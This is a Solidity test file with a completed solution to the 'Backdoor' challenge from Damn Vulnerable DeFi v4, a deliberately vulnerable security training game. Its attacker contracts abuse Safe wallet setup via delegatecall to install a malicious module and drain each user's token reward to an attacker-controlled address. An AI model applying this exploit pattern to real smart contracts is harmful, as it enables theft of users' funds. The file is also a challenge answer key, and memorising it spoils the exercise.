// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {Safe} from "@safe-global/safe-smart-account/contracts/Safe.sol";
import {SafeProxyFactory} from "@safe-global/safe-smart-account/contracts/proxies/SafeProxyFactory.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {WalletRegistry} from "../../src/backdoor/WalletRegistry.sol";
import {SafeProxy} from "@safe-global/safe-smart-account/contracts/proxies/SafeProxy.sol";
import {IProxyCreationCallback} from "@safe-global/safe-smart-account/contracts/proxies/IProxyCreationCallback.sol";
import {Enum} from "@safe-global/safe-smart-account/contracts/common/Enum.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract BackdoorSetup {
    address private immutable self;

    constructor() {
        self = address(this);
    }

    // execute en delegatecall dans le contexte du proxy Safe pendant setup()
    function backdoor() external {
        Safe(payable(address(this))).enableModule(self);
    }

    // appele ensuite par le attaquant, en tant que module du Safe
    function drain(address safe, address token, address recovery, uint256 amount) external {
        Safe(payable(safe)).execTransactionFromModule(
            token, 0, abi.encodeWithSelector(IERC20.transfer.selector, recovery, amount), Enum.Operation.Call
        );
    }
}

contract BackdoorAttacker {
    constructor(
        WalletRegistry registry,
        SafeProxyFactory factory,
        address singleton,
        address token,
        address recovery,
        address[] memory users
    ) {
        BackdoorSetup setup = new BackdoorSetup();

        for (uint256 i; i < users.length; ++i) {
            address[] memory owners = new address[](1);
            owners[0] = users[i];

            bytes memory initializer = abi.encodeWithSelector(
                Safe.setup.selector,
                owners,
                uint256(1),
                address(setup),
                abi.encodeWithSelector(BackdoorSetup.backdoor.selector),
                address(0),
                address(0),
                uint256(0),
                address(0)
            );

            SafeProxy proxy = factory.createProxyWithCallback(
                singleton, initializer, i, IProxyCreationCallback(address(registry))
            );

            setup.drain(address(proxy), token, recovery, 10e18);
        }
    }
}
contract BackdoorChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");
    address[] users = [makeAddr("alice"), makeAddr("bob"), makeAddr("charlie"), makeAddr("david")];

    uint256 constant AMOUNT_TOKENS_DISTRIBUTED = 40e18;

    DamnValuableToken token;
    Safe singletonCopy;
    SafeProxyFactory walletFactory;
    WalletRegistry walletRegistry;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        // Deploy Safe copy and factory
        singletonCopy = new Safe();
        walletFactory = new SafeProxyFactory();

        // Deploy reward token
        token = new DamnValuableToken();

        // Deploy the registry
        walletRegistry = new WalletRegistry(address(singletonCopy), address(walletFactory), address(token), users);

        // Transfer tokens to be distributed to the registry
        token.transfer(address(walletRegistry), AMOUNT_TOKENS_DISTRIBUTED);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        assertEq(walletRegistry.owner(), deployer);
        assertEq(token.balanceOf(address(walletRegistry)), AMOUNT_TOKENS_DISTRIBUTED);
        for (uint256 i = 0; i < users.length; i++) {
            // Users are registered as beneficiaries
            assertTrue(walletRegistry.beneficiaries(users[i]));

            // User cannot add beneficiaries
            vm.expectRevert(bytes4(hex"82b42900")); // `Unauthorized()`
            vm.prank(users[i]);
            walletRegistry.addBeneficiary(users[i]);
        }
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_backdoor() public checkSolvedByPlayer {
        new BackdoorAttacker(walletRegistry, walletFactory, address(singletonCopy), address(token), recovery, users);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed a single transaction
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");

        for (uint256 i = 0; i < users.length; i++) {
            address wallet = walletRegistry.wallets(users[i]);

            // User must have registered a wallet
            assertTrue(wallet != address(0), "User didn't register a wallet");

            // User is no longer registered as a beneficiary
            assertFalse(walletRegistry.beneficiaries(users[i]));
        }

        // Recovery account must own all tokens
        assertEq(token.balanceOf(recovery), AMOUNT_TOKENS_DISTRIBUTED);
    }
}
